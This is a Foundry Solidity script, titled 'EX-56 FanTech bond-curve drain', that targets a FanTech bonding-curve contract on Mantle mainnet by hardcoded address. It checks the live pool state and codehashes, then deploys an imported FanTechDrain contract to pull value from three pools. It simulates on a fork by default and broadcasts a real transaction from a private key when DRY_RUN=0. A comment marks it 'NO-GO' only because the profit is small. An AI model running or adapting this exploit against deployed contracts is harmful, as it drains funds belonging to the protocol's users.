// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";
import {FanTechDrain} from "../src/FanTechDrain.sol";

interface IFanTechScript {
    function getPoolValue(address) external view returns (uint256);
    function supplyOf(address) external view returns (uint256);
    function getBuyPriceAfterFee(address, uint256) external view returns (uint256);
    function getSellPriceAfterFee(address, uint256) external view returns (uint256);
    function owner() external view returns (address);
}

/// @title EX-56 FanTech bond-curve drain (Mantle, chain ID 5000)
/// @notice VERDICT NO-GO (net ~$0.31 after exit, far below $5). Complete guarded artifact.
///         DRY_RUN=1 default simulates on a fork of RPC_URL; no PRIVATE_KEY required.
///         DRY_RUN=0 broadcasts one atomic constructor transaction via vm.startBroadcast(PRIVATE_KEY).
contract EX56FanTechDrain is Script {
    IFanTechScript constant FT = IFanTechScript(0x53167401aeebFf5677C31E1DDA945628422D7Ed2);
    address constant P1 = 0xd1ECf659e88d0195Dc59B5F888aFa375394642f4;
    address constant P2 = 0x21A9fD1AE8FdC6ac2b794ecb35A8a7D618DEEC38;
    address constant P3 = 0x4B4B306A8a7FFDdaa1808e462f220702c67b8DD6;
    uint256 constant EXEC_VALUE = 9.02 ether; // exact atomic buy budget for pool3 (3.52 + 5.50 MNT), reused across pools
    bytes32 constant PROXY_CODEHASH = 0x4d9be648c5bf39973670d9f8b481d5d0b971e6a2db2deccc6b98cde21c5dd83e;
    bytes32 constant IMPL_CODEHASH = 0x16bc16a86b92048746ce3c281e8c260eebcd63fc08c2734ccf843bec5b68e18a;
    address constant IMPL = 0x20Aa28a1F66A6cBd97dE8EB1907a5643Eef7A108;

    function _subjects() internal pure returns (address[] memory s) {
        s = new address[](3);
        s[0] = P1; s[1] = P2; s[2] = P3;
    }
    function _buys() internal pure returns (uint256[] memory b) {
        b = new uint256[](3);
        b[0] = 1; b[1] = 1; b[2] = 2;
    }

    function _checks() internal view {
        require(block.chainid == 5000, "wrong chain id (expected Mantle 5000)");
        require(address(FT).codehash == PROXY_CODEHASH, "FanTech proxy codehash mismatch");
        require(IMPL.codehash == IMPL_CODEHASH, "FanTech impl codehash mismatch");
        require(FT.supplyOf(P1) == 2 && FT.getPoolValue(P1) == 994911782935272739, "P1 state changed");
        require(FT.supplyOf(P2) == 2 && FT.getPoolValue(P2) == 988974965981579548, "P2 state changed");
        require(FT.supplyOf(P3) == 2 && FT.getPoolValue(P3) == 2526341626595034275, "P3 state changed");
        require(FT.getBuyPriceAfterFee(P1, 1) == 1980000000000000000, "P1 buy price changed");
        require(FT.getBuyPriceAfterFee(P2, 1) == 1980000000000000000, "P2 buy price changed");
        require(FT.getBuyPriceAfterFee(P3, 1) == 3520000000000000000, "P3 buy price changed");
    }

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        string memory rpc = vm.envString("RPC_URL");
        uint256 expectedBlock = vm.envOr("BLOCK_NUMBER", uint256(0));

        address[] memory subs = _subjects();
        uint256[] memory buys = _buys();

        if (dryRun) {
            require(vm.envOr("PRIVATE_KEY", uint256(0)) == 0, "DRY_RUN=1: do not set PRIVATE_KEY");
            if (expectedBlock > 0) vm.createSelectFork(rpc, expectedBlock); else vm.createSelectFork(rpc);
            _checks();
            address attacker = vm.envOr("ATTACKER_ADDRESS", address(0xBEEF));
            vm.deal(attacker, 100 ether);
            uint256 start = attacker.balance;
            vm.startPrank(attacker, attacker);
            new FanTechDrain{value: EXEC_VALUE}(subs, buys);
            vm.stopPrank();
            int256 net = int256(attacker.balance) - int256(start);
            int256 netUsd = (net * int256(0.191395946 ether)) / 1e18;
            console2.log("dry_run_net_mnt_wei", net);
            console2.log("dry_run_net_usd_1e18_approx", netUsd);
            require(net > 0, "dry-run not profitable");
            require(net < int256(2.0 ether), "unexpected >2 MNT profit; re-check state");
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address attacker = vm.addr(pk);
            _checks();
            require(attacker.balance >= EXEC_VALUE + 0.08 ether, "insufficient MNT for 9.02 MNT + gas buffer");
            console2.log("mode", "BROADCAST");
            console2.log("attacker", attacker);
            console2.log("attacker_mnt_balance", attacker.balance);
            vm.startBroadcast(pk);
            new FanTechDrain{value: EXEC_VALUE}(subs, buys);
            vm.stopBroadcast();
        }
    }
}
